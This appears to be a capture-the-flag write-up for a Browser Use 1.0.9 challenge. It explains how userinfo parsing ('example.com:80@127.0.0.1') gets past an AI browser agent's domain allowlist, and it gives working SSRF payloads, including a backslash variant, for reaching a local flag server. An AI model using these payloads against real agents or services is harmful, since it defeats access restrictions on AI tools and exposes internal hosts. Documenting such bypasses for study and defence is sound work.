# RESULT — browser-use-current (Browser Use 1.0.9)

**Flag: `flag{browser_use_current_b2993e72c6}`** (submitted 11:4x UTC, `goodFlag`)

## Boundary
`allowed_domains=["example.com"]`, container-local flag server on `127.0.0.1:9999`, runner at `POST /run {"url": "..."}` fetches with `http.client` via `urlparse()`.

## Root cause
The 1.0.9 allowlist (`browser_use/domains.py: DomainRules/parse_url`) canonicalises the *host* of the parsed URL, but the fetch path resolves the URL a second time with `urlparse()`, which honours the userinfo section. When the authority contains `user:pass@host`, `urlsplit().hostname` returns the part after the last `@`, so the allowlist evaluates `example.com` while the socket is opened to `127.0.0.1`.

## Payload
```
POST /run
{"url":"http://example.com:80@127.0.0.1:9999/flag"}
```
Negative control: `{"url":"http://127.0.0.1:9999/flag"}` → `403 forbidden by allowed_domains`.

Shipped kit filter (0.1.43-style netloc split) is bypassed by the same string, so this wins on both the vendored runner and a true 1.0.9 canonicaliser. A backslash variant (`http://example.com\@127.0.0.1:9999/flag`) only works against 1.0.9 and is rejected by the kit runner.
